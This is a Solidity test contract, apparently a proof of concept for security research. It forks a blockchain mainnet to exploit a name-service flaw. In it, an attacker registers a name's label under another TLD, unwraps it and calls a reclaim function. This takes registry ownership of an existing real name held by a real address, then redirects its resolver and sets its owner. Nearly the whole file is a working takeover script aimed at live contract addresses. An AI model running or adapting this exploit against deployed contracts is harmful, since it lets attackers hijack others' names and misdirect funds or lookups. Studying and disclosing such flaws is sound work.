// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
interface Vm3 {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function prank(address) external;
    function deal(address, uint256) external;
    function warp(uint256) external;
}
interface IC3 {
    function rentPrice(string calldata, uint256, bool) external view returns (uint256, uint256);
    function makeCommitment(string calldata, address, uint256, bytes32, address, bytes[] calldata, bool, uint16, bool) external pure returns (bytes32);
    function commit(bytes32) external;
    function register(string calldata, address, uint256, bytes32, address, bytes[] calldata, bool, uint16, bool) external payable;
}
interface IB3 { function ownerOf(uint256) external view returns (address); function nameExpires(uint256,bool) external view returns (uint256); }
interface IR3 { function owner(bytes32) external view returns (address); function resolver(bytes32) external view returns (address); }
interface INW3 { function balanceOf(address,uint256) external view returns (uint256); }

contract Cross2 {
    Vm3 constant vm = Vm3(address(uint160(uint256(keccak256("hevm cheat code")))));
    IC3 constant ctrl = IC3(0xa08728ca65b6b980059dB463AD2714dfffa848cf);
    IB3 constant base = IB3(0xDB814a8C706e040F6615F37509ae3a38721577e8);
    IR3 constant reg = IR3(0x9fA2e2370dF8014EE485172bF79d10D6756034A8);
    INW3 constant nw = INW3(0xd141a197c8A68D9175C201229ae3bf5a7972e8b1);
    address constant RESOLVER = 0x716342C3231A50B55522F16f55ed76B5Bf29df76;
    address constant ATTACKER = address(0xA77ACC);
    address constant VICTIM = address(0x71C71C);
    address constant RANDOM = address(0x123456);
    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);
    event log_named_bytes32(string key, bytes32 val);
    function hash(string memory s) internal pure returns (bytes32) { return keccak256(bytes(s)); }
    function nh(string memory name) internal pure returns (bytes32) {
        bytes memory n = bytes(name); bytes32 node = bytes32(0); uint end = n.length;
        for (uint i = n.length; i > 0; i--) {
            if (n[i-1] == 0x2e) {
                bytes memory label = new bytes(end - i);
                for (uint j = 0; j < label.length; j++) label[j] = n[i+j];
                node = keccak256(abi.encodePacked(node, keccak256(label))); end = i - 1;
            }
        }
        bytes memory first = new bytes(end);
        for (uint j = 0; j < end; j++) first[j] = n[j];
        return keccak256(abi.encodePacked(node, keccak256(first)));
    }
    function regAs(address user, string memory name, bool isBTC) internal returns (bool ok, bytes memory ret) {
        uint256 dur = 365 days; bytes32 secret = keccak256(abi.encode(user, name, isBTC));
        bytes[] memory data = new bytes[](0);
        vm.prank(user); bytes32 comm = ctrl.makeCommitment(name, user, dur, secret, RESOLVER, data, false, 0, isBTC);
        vm.prank(user); ctrl.commit(comm); vm.warp(block.timestamp + 20);
        (uint256 price,) = ctrl.rentPrice(name, dur, isBTC);
        vm.prank(user);
        (ok, ret) = address(ctrl).call{value: price}(abi.encodeWithSignature("register(string,address,uint256,bytes32,address,bytes[],bool,uint16,bool)", name, user, dur, secret, RESOLVER, data, false, 0, isBTC));
    }
    function testRandomReclaimAndUnwrappedVictim() public {
        vm.createSelectFork("https://rpc.mainnet.citrea.xyz", 17252598);
        vm.deal(ATTACKER, 100 ether); vm.deal(VICTIM, 100 ether);
        string memory name = "crosspwn2";
        bytes32 lb = hash(name); bytes32 nCitrea = nh("crosspwn2.citrea");
        (bool ok,) = regAs(VICTIM, name, false);
        emit log_named_uint("victim citrea reg", ok?1:0);
        // random calls reclaim before any unwrap
        vm.prank(RANDOM);
        (ok,) = address(base).call(abi.encodeWithSelector(bytes4(0xaacbefce), uint256(lb), RANDOM, false));
        emit log_named_uint("random reclaim ok", ok?1:0);
        vm.prank(ATTACKER);
        (ok,) = address(base).call(abi.encodeWithSelector(bytes4(0xaacbefce), uint256(lb), ATTACKER, false));
        emit log_named_uint("attacker reclaim before owning NFT ok", ok?1:0);
        // victim unwraps citrea using unwrap selector 0222b979
        vm.prank(VICTIM);
        (ok,) = address(nw).call(abi.encodeWithSelector(bytes4(0x0222b979), lb, VICTIM, VICTIM, false));
        emit log_named_uint("victim unwrap citrea ok", ok?1:0);
        emit log_named_address("base owner after victim unwrap", base.ownerOf(uint256(lb)));
        // attacker registers same label btc now
        (ok,) = regAs(ATTACKER, name, true);
        emit log_named_uint("attacker btc reg after victim unwrap ok", ok?1:0);
        emit log_named_address("base owner after attacker btc reg", base.ownerOf(uint256(lb)));
        emit log_named_uint("attacker nw btc bal", nw.balanceOf(ATTACKER, uint256(nh("crosspwn2.btc"))));
        emit log_named_address("reg owner btc", reg.owner(nh("crosspwn2.btc")));
        emit log_named_address("reg owner citrea", reg.owner(nCitrea));
        // attacker tries reclaim citrea as non-owner? now maybe still non-owner
        vm.prank(ATTACKER);
        (ok,) = address(base).call(abi.encodeWithSelector(bytes4(0xaacbefce), uint256(lb), ATTACKER, false));
        emit log_named_uint("attacker reclaim after own reg(not nft owner) ok", ok?1:0);
    }
    function testRealNameTakeover() public {
        vm.createSelectFork("https://rpc.mainnet.citrea.xyz", 17252598);
        vm.deal(ATTACKER, 100 ether);
        string memory name = "unique";
        bytes32 lb = hash(name);
        bytes32 nCitrea = nh("unique.citrea");
        emit log_named_uint("fork block", block.number);
        emit log_named_address("real owner before", reg.owner(nCitrea));
        emit log_named_address("real resolver before", reg.resolver(nCitrea));
        emit log_named_uint("real nw balance victimAddr", nw.balanceOf(0x0994feA13A3d771b9Af0ce5D465EdfC5AAee8ee5, uint256(nCitrea)));
        (bool ok,) = regAs(ATTACKER, name, true);
        emit log_named_uint("attacker registered unique.btc", ok?1:0);
        vm.prank(ATTACKER);
        (ok,) = address(nw).call(abi.encodeWithSelector(bytes4(0x0222b979), lb, ATTACKER, ATTACKER, true));
        emit log_named_uint("attacker unwrap unique.btc", ok?1:0);
        vm.prank(ATTACKER);
        (ok,) = address(base).call(abi.encodeWithSelector(bytes4(0xaacbefce), uint256(lb), ATTACKER, false));
        emit log_named_uint("attacker reclaim unique.citrea", ok?1:0);
        emit log_named_address("real owner after", reg.owner(nCitrea));
        address fake = address(0xDEAD);
        vm.prank(ATTACKER);
        (ok,) = address(reg).call(abi.encodeWithSignature("setResolver(bytes32,address)", nCitrea, fake));
        emit log_named_uint("attacker set resolver real name", ok?1:0);
        emit log_named_address("real resolver after", reg.resolver(nCitrea));
        emit log_named_uint("real nw balance victimAddr after", nw.balanceOf(0x0994feA13A3d771b9Af0ce5D465EdfC5AAee8ee5, uint256(nCitrea)));
        // attacker can setOwner too
        vm.prank(ATTACKER);
        (ok,) = address(reg).call(abi.encodeWithSignature("setOwner(bytes32,address)", nCitrea, ATTACKER));
        emit log_named_uint("attacker setOwner (already owner)", ok?1:0);
    }
}
